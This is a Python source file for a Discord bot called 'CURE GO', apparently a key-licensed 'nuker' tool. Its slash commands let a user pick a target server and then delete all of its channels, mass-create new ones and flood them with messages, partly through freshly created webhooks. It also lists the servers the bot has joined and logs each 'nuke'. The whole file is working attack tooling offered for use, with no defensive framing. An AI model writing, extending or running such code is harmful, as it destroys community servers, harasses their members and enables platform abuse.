import discord
from discord import app_commands
from discord.ext import commands
import asyncio
import os
import sys
from datetime import datetime, timezone
import json
import random
import requests
import time

# ASCII ART
ASCII_ART = """
   ██████╗██╗   ██╗██████╗ ███████╗     ██████╗  ██████╗ 
  ██╔════╝██║   ██║██╔══██╗██╔════╝    ██╔════╝ ██╔═══██╗
  ██║     ██║   ██║██████╔╝█████╗      ██║  ███╗██║   ██║
  ██║     ██║   ██║██╔══██╗██╔══╝      ██║   ██║██║   ██║
  ╚██████╗╚██████╔╝██║  ██║███████╗    ╚██████╔╝╚██████╔╝
   ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝     ╚═════╝  ╚═════╝ 
                    CURE GO - Slash Commands
"""

print(ASCII_ART)

# Get token from environment
token = os.environ.get("DISCORD_TOKEN")
if not token:
    print("ERROR: No DISCORD_TOKEN environment variable set")
    sys.exit(1)

# Auth API URL for key validation
AUTH_API_URL = os.environ.get("AUTH_API_URL", "https://curego-2.onrender.com")

# Bot setup
intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

# Store redeemed keys per user - PERSISTENT
redeemed_users = {}  # {user_id: {"key": "...", "username": "...", "expires": "...", "redeemed_at": datetime}}
KEYS_FILE = "redeemed_keys.json"

def load_keys():
    """Load redeemed keys from file"""
    global redeemed_users
    if os.path.exists(KEYS_FILE):
        try:
            with open(KEYS_FILE, "r") as f:
                data = json.load(f)
                # Convert datetime strings back to datetime objects
                for user_id, user_data in data.items():
                    if "redeemed_at" in user_data:
                        user_data["redeemed_at"] = datetime.fromisoformat(user_data["redeemed_at"])
                redeemed_users = {int(k): v for k, v in data.items()}
                print(f"Loaded {len(redeemed_users)} redeemed keys from file")
        except Exception as e:
            print(f"Error loading keys: {e}")
            redeemed_users = {}

def save_keys():
    """Save redeemed keys to file"""
    try:
        data = {}
        for user_id, user_data in redeemed_users.items():
            # Convert datetime to string for JSON
            save_data = user_data.copy()
            if "redeemed_at" in save_data:
                save_data["redeemed_at"] = save_data["redeemed_at"].isoformat()
            data[str(user_id)] = save_data
        
        with open(KEYS_FILE, "w") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        print(f"Error saving keys: {e}")

class CureBot:
    def __init__(self):
        self.target_guild = None
        self.spam_active = False
        self.spam_message = ""
        self.spam_tasks = []
        self.webhook_tasks = []
        self.logs = []

    async def validate_key(self, key: str):
        """Validate key with auth bot"""
        try:
            response = requests.post(
                f"{AUTH_API_URL}/validate",
                json={"key": key},
                timeout=5
            )
            return response.json()
        except Exception as e:
            print(f"Key validation error: {e}")
            return {"valid": False, "error": str(e)}

    def check_user_access(self, user_id: int) -> tuple[bool, str]:
        """Check if user has valid redeemed key"""
        if user_id not in redeemed_users:
            return False, "No key redeemed. Use `/redeem <key>` first."
        
        user_data = redeemed_users[user_id]
        # Could add expiration check here if needed
        return True, f"Authorized as {user_data['username']}"

    async def spam_loop(self, channel):
        """Spam messages in a channel"""
        while self.spam_active:
            try:
                await channel.send(self.spam_message)
            except:
                pass
            await asyncio.sleep(0.3)

    async def webhook_spam_loop(self, channel, msg):
        """Create webhooks and spam"""
        try:
            webhook_names = ["304123", str(random.randint(100000, 999999))]
            webhooks = []
            
            for name in webhook_names:
                try:
                    wh = await channel.create_webhook(name=name)
                    webhooks.append(wh)
                except:
                    pass
            
            for wh in webhooks:
                for _ in range(50):
                    if not self.spam_active:
                        break
                    try:
                        await wh.send(msg, username="304123")
                    except:
                        pass
                    await asyncio.sleep(0.2)
        except:
            pass

cure_bot = CureBot()

@bot.event
async def on_ready():
    # Load previously redeemed keys
    load_keys()
    
    print(f"\nBot Online: {bot.user}")
    print(f"Servers: {len(bot.guilds)}")
    print(f"Auth API: {AUTH_API_URL}")
    print(f"Authorized Users: {len(redeemed_users)}")
    print(f"\nUse /redeem <key> to get access")
    
    try:
        synced = await bot.tree.sync()
        print(f"Synced {len(synced)} slash commands\n")
    except Exception as e:
        print(f"Failed to sync commands: {e}\n")

# ==================== SLASH COMMANDS ====================

@bot.tree.command(name="redeem", description="Redeem a 24-hour access key")
@app_commands.describe(key="Your 24-hour access key from !genkey")
async def redeem(interaction: discord.Interaction, key: str):
    """Redeem an access key"""
    await interaction.response.defer(ephemeral=True)
    
    # Validate key with auth bot
    result = await cure_bot.validate_key(key)
    
    if result.get("valid"):
        redeemed_users[interaction.user.id] = {
            "key": key,
            "username": result.get("user", "Unknown"),
            "expires": result.get("expires"),
            "time_left": result.get("time_left"),
            "redeemed_at": datetime.utcnow()
        }
        
        # Save to file for persistence
        save_keys()
        
        embed = discord.Embed(
            title="Key Redeemed Successfully",
            description=f"Welcome, **{result.get('user')}**",
            color=0x4bd18f
        )
        embed.set_author(
            name=interaction.user.name,
            icon_url=interaction.user.display_avatar.url
        )
        embed.add_field(name="Time Remaining", value=result.get("time_left", "Unknown"), inline=False)
        embed.add_field(name="Access Level", value="All commands unlocked", inline=False)
        embed.set_footer(text="CURE GO | Access granted")
        await interaction.followup.send(embed=embed, ephemeral=True)
    else:
        embed = discord.Embed(
            title="Key Validation Failed",
            description=result.get("error", "Invalid or expired key"),
            color=0xff5555
        )
        embed.set_author(
            name=interaction.user.name,
            icon_url=interaction.user.display_avatar.url
        )
        embed.add_field(name="How to get a key", value="Use `!genkey` command with the auth bot", inline=False)
        embed.set_footer(text="CURE GO | Access denied")
        await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="status", description="Check your access status and bot info")
async def status(interaction: discord.Interaction):
    """Show bot and user status"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    
    embed = discord.Embed(
        title="CURE GO Status",
        color=0x64c8ff if has_access else 0xffc107
    )
    embed.set_author(
        name=interaction.user.name,
        icon_url=interaction.user.display_avatar.url
    )
    
    # User access
    if has_access:
        user_data = redeemed_users[interaction.user.id]
        embed.add_field(
            name="Access Status",
            value=f"**Authorized**\nUser: {user_data['username']}\nTime: {user_data.get('time_left', 'Unknown')}",
            inline=False
        )
    else:
        embed.add_field(name="Access Status", value="No key redeemed", inline=False)
    
    # Bot info
    embed.add_field(name="Bot", value=f"{bot.user.name}", inline=True)
    embed.add_field(name="Servers", value=f"{len(bot.guilds)}", inline=True)
    
    # Target info
    if cure_bot.target_guild:
        embed.add_field(
            name="Target",
            value=f"{cure_bot.target_guild.name}\nChannels: {len(cure_bot.target_guild.channels)}",
            inline=False
        )
    else:
        embed.add_field(name="Target", value="None set", inline=False)
    
    embed.add_field(name="Spam Active", value="Yes" if cure_bot.spam_active else "No", inline=True)
    embed.set_footer(text="CURE GO | System Status")
    
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="servers", description="List all servers the bot is in")
async def servers(interaction: discord.Interaction):
    """List bot's servers"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not bot.guilds:
        embed = discord.Embed(description="No servers found", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    embed = discord.Embed(title=f"Servers ({len(bot.guilds)})", color=0x64c8ff)
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    
    server_list = ""
    for i, guild in enumerate(bot.guilds[:25], 1):
        server_list += f"`{i}.` **{guild.name}** (ID: `{guild.id}`)\n"
        server_list += f"   Members: {guild.member_count} | Channels: {len(guild.channels)}\n\n"
    
    embed.description = server_list
    embed.set_footer(text="CURE GO | Server List")
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="target", description="Set target server by name")
@app_commands.describe(name="Server name (partial match)")
async def target(interaction: discord.Interaction, name: str):
    """Set target server"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    for guild in bot.guilds:
        if name.lower() in guild.name.lower():
            cure_bot.target_guild = guild
            embed = discord.Embed(
                title="Target Set",
                description=f"**{guild.name}**\nID: `{guild.id}`",
                color=0x4bd18f
            )
            embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
            embed.add_field(name="Members", value=guild.member_count, inline=True)
            embed.add_field(name="Channels", value=len(guild.channels), inline=True)
            embed.set_footer(text="CURE GO | Target Selected")
            await interaction.response.send_message(embed=embed, ephemeral=True)
            return
    
    embed = discord.Embed(description=f"Server '{name}' not found", color=0xff5555)
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="targetid", description="Set target server by ID")
@app_commands.describe(server_id="Server ID")
async def targetid(interaction: discord.Interaction, server_id: str):
    """Set target server by ID"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    try:
        guild_id = int(server_id)
        guild = bot.get_guild(guild_id)
        
        if guild:
            cure_bot.target_guild = guild
            embed = discord.Embed(
                title="Target Set",
                description=f"**{guild.name}**\nID: `{guild.id}`",
                color=0x4bd18f
            )
            embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
            embed.add_field(name="Members", value=guild.member_count, inline=True)
            embed.add_field(name="Channels", value=len(guild.channels), inline=True)
            embed.set_footer(text="CURE GO | Target Selected")
            await interaction.response.send_message(embed=embed, ephemeral=True)
        else:
            embed = discord.Embed(description=f"Server with ID {server_id} not found", color=0xff5555)
            embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
            await interaction.response.send_message(embed=embed, ephemeral=True)
    except ValueError:
        embed = discord.Embed(description="Invalid server ID", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="nuke", description="Full nuke operation - delete all channels and create new ones")
@app_commands.describe(
    count="Number of channels to create (default: 50)",
    name="Channel name (default: nuked)",
    text="Spam message (default: DESTROYED)"
)
async def nuke(interaction: discord.Interaction, count: int = 50, name: str = "nuked", text: str = "DESTROYED"):
    """Nuke the target server"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not cure_bot.target_guild:
        embed = discord.Embed(description="No target set. Use /target or /targetid first", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    await interaction.response.defer(ephemeral=True)
    
    # Stop existing spam
    cure_bot.spam_active = False
    for task in cure_bot.spam_tasks + cure_bot.webhook_tasks:
        task.cancel()
    cure_bot.spam_tasks.clear()
    cure_bot.webhook_tasks.clear()
    
    # Delete all channels
    deleted = 0
    for channel in cure_bot.target_guild.channels:
        try:
            await channel.delete()
            deleted += 1
        except:
            pass
    
    # Create new channels and start spam
    cure_bot.spam_active = True
    cure_bot.spam_message = text
    
    created = 0
    for i in range(count):
        try:
            new_channel = await cure_bot.target_guild.create_text_channel(name)
            created += 1
            
            task1 = asyncio.create_task(cure_bot.spam_loop(new_channel))
            task2 = asyncio.create_task(cure_bot.webhook_spam_loop(new_channel, text))
            cure_bot.spam_tasks.append(task1)
            cure_bot.webhook_tasks.append(task2)
        except:
            pass
    
    # Log
    cure_bot.logs.append({
        "time": datetime.utcnow().isoformat(),
        "guild": cure_bot.target_guild.name,
        "action": f"nuke (created: {created}, deleted: {deleted})",
        "user": interaction.user.name
    })
    
    embed = discord.Embed(
        title="NUKE COMPLETE",
        description=f"**{cure_bot.target_guild.name}**",
        color=0xff5555
    )
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    embed.add_field(name="Channels Deleted", value=deleted, inline=True)
    embed.add_field(name="Channels Created", value=created, inline=True)
    embed.add_field(name="Spam Active", value="Yes", inline=True)
    embed.set_footer(text="CURE GO | Operation Complete")
    
    await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="spam", description="Create channels and spam them")
@app_commands.describe(
    count="Number of channels (default: 30)",
    channel_name="Channel name (default: spam)",
    message="Spam message (default: SPAM)"
)
async def spam(interaction: discord.Interaction, count: int = 30, channel_name: str = "spam", message: str = "SPAM"):
    """Create and spam channels"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not cure_bot.target_guild:
        embed = discord.Embed(description="No target set", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    await interaction.response.defer(ephemeral=True)
    
    cure_bot.spam_active = True
    cure_bot.spam_message = message
    
    created = 0
    for i in range(count):
        try:
            channel = await cure_bot.target_guild.create_text_channel(channel_name)
            created += 1
            task = asyncio.create_task(cure_bot.spam_loop(channel))
            cure_bot.spam_tasks.append(task)
        except:
            pass
    
    embed = discord.Embed(
        title="Spam Started",
        description=f"Created {created} channels",
        color=0x4bd18f
    )
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    embed.set_footer(text="CURE GO | Spam Active")
    await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="spamall", description="Spam all existing channels")
@app_commands.describe(message="Spam message (default: SPAM)")
async def spamall(interaction: discord.Interaction, message: str = "SPAM"):
    """Spam all existing channels"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not cure_bot.target_guild:
        embed = discord.Embed(description="No target set", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    await interaction.response.defer(ephemeral=True)
    
    cure_bot.spam_active = True
    cure_bot.spam_message = message
    
    channels = [ch for ch in cure_bot.target_guild.channels if isinstance(ch, discord.TextChannel)]
    
    for channel in channels:
        try:
            task1 = asyncio.create_task(cure_bot.spam_loop(channel))
            task2 = asyncio.create_task(cure_bot.webhook_spam_loop(channel, message))
            cure_bot.spam_tasks.append(task1)
            cure_bot.webhook_tasks.append(task2)
        except:
            pass
    
    embed = discord.Embed(
        title="Spam Started",
        description=f"Spamming {len(channels)} channels",
        color=0x4bd18f
    )
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    embed.set_footer(text="CURE GO | Spam Active")
    await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="delch", description="Delete all channels in target server")
async def delch(interaction: discord.Interaction):
    """Delete all channels"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not cure_bot.target_guild:
        embed = discord.Embed(description="No target set", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    await interaction.response.defer(ephemeral=True)
    
    cure_bot.spam_active = False
    deleted = 0
    
    for channel in cure_bot.target_guild.channels:
        try:
            await channel.delete()
            deleted += 1
        except:
            pass
    
    embed = discord.Embed(
        title="Channels Deleted",
        description=f"Deleted {deleted} channels",
        color=0xffc107
    )
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    embed.set_footer(text="CURE GO | Operation Complete")
    await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="stop", description="Stop all spam activity")
async def stop(interaction: discord.Interaction):
    """Stop spam"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    cure_bot.spam_active = False
    for task in cure_bot.spam_tasks + cure_bot.webhook_tasks:
        task.cancel()
    cure_bot.spam_tasks.clear()
    cure_bot.webhook_tasks.clear()
    
    embed = discord.Embed(
        title="Spam Stopped",
        description="All spam tasks cancelled",
        color=0x64c8ff
    )
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    embed.set_footer(text="CURE GO | Spam Stopped")
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="logs", description="View recent activity logs")
async def logs(interaction: discord.Interaction):
    """Show logs"""
    has_access, msg = cure_bot.check_user_access(interaction.user.id)
    if not has_access:
        embed = discord.Embed(description=msg, color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if not cure_bot.logs:
        embed = discord.Embed(description="No logs available", color=0xff5555)
        embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    embed = discord.Embed(title="Recent Logs", color=0x64c8ff)
    embed.set_author(name=interaction.user.name, icon_url=interaction.user.display_avatar.url)
    
    log_text = ""
    for log in cure_bot.logs[-10:]:
        log_text += f"**{log['time'][:19]}**\n"
        log_text += f"Server: {log['guild']}\n"
        log_text += f"Action: {log['action']}\n"
        log_text += f"User: {log['user']}\n\n"
    
    embed.description = log_text
    embed.set_footer(text="CURE GO | Activity Log")
    await interaction.response.send_message(embed=embed, ephemeral=True)

# Run bot
if __name__ == "__main__":
    try:
        bot.run(token)
    except Exception as e:
        print(f"Error: {e}")
